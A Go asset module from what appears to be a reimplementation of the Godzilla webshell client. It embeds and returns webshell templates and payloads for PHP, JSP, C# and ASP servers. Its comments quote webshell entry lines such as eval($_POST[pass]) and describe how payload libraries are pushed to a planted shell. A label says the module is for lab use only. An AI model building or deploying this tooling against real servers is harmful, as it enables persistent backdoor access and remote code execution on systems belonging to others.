// Package assets 内嵌哥斯拉官方模板（来自 godzilla.jar，仅用于靶场验证）。
package assets

import (
	_ "embed"
)

// ---- PHP ----

//go:embed php_shell.bin
var phpShell []byte

//go:embed php_payload.php
var phpPayload []byte

//go:embed php_shell_raw.bin
var phpShellRaw []byte

//go:embed php_shell_eval.bin
var phpShellEval []byte

// PHPShellTemplate 返回 PHP_XOR_BASE64 马的原始模板，含 {pass} / {secretKey} 占位符。
func PHPShellTemplate() []byte { return phpShell }

// PHPShellRawTemplate 返回 PHP_XOR_RAW 马的模板（读 php://input，裸 XOR）。
func PHPShellRawTemplate() []byte { return phpShellRaw }

// PHPShellEvalTemplate 返回 PHP_EVAL_XOR_BASE64 的入口马（eval($_POST[pass])）。
func PHPShellEvalTemplate() []byte { return phpShellEval }

// PHPPayload 返回 PHP 动态 payload（约 39KB 的函数库），首次连接时需推送给马。
func PHPPayload() []byte { return phpPayload }

// ---- Java ----

//go:embed java_payload.classs
var javaPayload []byte

//go:embed java_jsp_global.bin
var javaJSPGlobal []byte

//go:embed java_jsp_code.bin
var javaJSPCode []byte

//go:embed java_jsp_raw_global.bin
var javaJSPRawGlobal []byte

//go:embed java_jsp_raw_code.bin
var javaJSPRawCode []byte

//go:embed java_shell.jsp
var javaShellJSP []byte

//go:embed java_shell.jspx
var javaShellJSPX []byte

// JavaPayload 返回 Java 的 payload 类包（单个 class，内部用 ClassLoader 加载其余类）。
// 哥斯拉会先用 javassist 改类名再推，这里直接推原件——改名只影响 include() 加载额外类，
// 基础操作不需要（反编译 JavaShell.dynamicUpdateClassName 可证：改名失败时它本就回落原名）。
func JavaPayload() []byte { return javaPayload }

// JSPGlobalCode 返回 JSP 马的全局函数模板（含 {pass}/{secretKey} 占位符）。
func JSPGlobalCode() []byte { return javaJSPGlobal }

// JSPRequestCode 返回 JSP 马的请求处理逻辑模板。
func JSPRequestCode() []byte { return javaJSPCode }

// JSPRawGlobalCode 返回 RAW 变体的全局函数模板。
func JSPRawGlobalCode() []byte { return javaJSPRawGlobal }

// JSPRawRequestCode 返回 RAW 变体的请求处理模板。
func JSPRawRequestCode() []byte { return javaJSPRawCode }

// JSPShellTemplate 返回 shell.jsp 的外壳（<%!{globalCode}%><%{code}%>）。
func JSPShellTemplate() []byte { return javaShellJSP }

// JSPXShellTemplate 返回 shell.jspx 的外壳。
func JSPXShellTemplate() []byte { return javaShellJSPX }

// ---- C# ----

//go:embed csharp_payload.dll
var csharpPayload []byte

//go:embed csharp_base64.bin
var csharpBase64 []byte

//go:embed csharp_raw.bin
var csharpRaw []byte

//go:embed csharp_shell.aspx
var csharpASPX []byte

//go:embed csharp_shell.ashx
var csharpASHX []byte

//go:embed csharp_shell.asmx
var csharpASMX []byte

//go:embed csharp_shell_asmx_ws.asmx
var csharpASMXWS []byte

//go:embed csharp_asmx_request.bin
var csharpASMXRequest []byte

//go:embed csharp_eval.bin
var csharpEval []byte

//go:embed csharp_eval_shell.bin
var csharpEvalShell []byte

// CSharpEvalCodeTemplate 返回 CSHAP_EVAL_AES_BASE64 的自解码脚本（JScript）。
func CSharpEvalCodeTemplate() []byte { return csharpEval }

// CSharpEvalShellTemplate 返回该变体的入口页 `<%eval(Request.Item["{pass}"],"unsafe")%>`。
func CSharpEvalShellTemplate() []byte { return csharpEvalShell }

// CSharpPayload 返回 C# 的 payload 程序集（payload.dll，马端用 Assembly.Load 装载）。
func CSharpPayload() []byte { return csharpPayload }

// CSharpCodeTemplate 返回 loader 代码模板（raw=true 取 raw.bin）。
func CSharpCodeTemplate(raw bool) []byte {
	if raw {
		return csharpRaw
	}
	return csharpBase64
}

// CSharpASMXWebServiceTemplate 返回 CSHAP_ASMX_AES_BASE64 的 WebService 壳
// （WebMethod 名 = pass，代码内联）。
func CSharpASMXWebServiceTemplate() []byte { return csharpASMXWS }

// CSharpASMXRequestTemplate 返回 SOAP 请求信封模板（含 {pass} / {data} 占位）。
func CSharpASMXRequestTemplate() []byte { return csharpASMXRequest }

// CSharpShellTemplate 返回外层壳模板，suffix 取 aspx / ashx / asmx。
func CSharpShellTemplate(suffix string) []byte {
	switch suffix {
	case "ashx":
		return csharpASHX
	case "asmx":
		return csharpASMX
	}
	return csharpASPX
}

// ---- ASP ----

//go:embed asp_AspBase64.bin
var aspBase64 []byte

//go:embed asp_AspXorBae64.bin
var aspXorBase64 []byte

//go:embed asp_AspRaw.bin
var aspRaw []byte

//go:embed asp_AspXorRaw.bin
var aspXorRaw []byte

//go:embed asp_AspEvalBase64.bin
var aspEvalBase64 []byte

//go:embed asp_evalRequest.bin
var aspEvalRequest []byte

//go:embed asp_payload.asp
var aspPayload []byte

// ASPShellTemplate 返回 ASP loader 模板，className 取
// AspBase64 / AspXorBae64 / AspRaw / AspXorRaw / AspEvalBase64。
func ASPShellTemplate(className string) []byte {
	switch className {
	case "AspXorBae64":
		return aspXorBase64
	case "AspRaw":
		return aspRaw
	case "AspXorRaw":
		return aspXorRaw
	case "AspEvalBase64":
		return aspEvalBase64
	}
	return aspBase64
}

// ASPEvalRequestTemplate 返回 `eval request(...)` 的自解码包（含 {hexCode}）。
func ASPEvalRequestTemplate() []byte { return aspEvalRequest }

// ASPPayload 返回 ASP 动态 payload（文本，和 PHP 一样直推）。
func ASPPayload() []byte { return aspPayload }
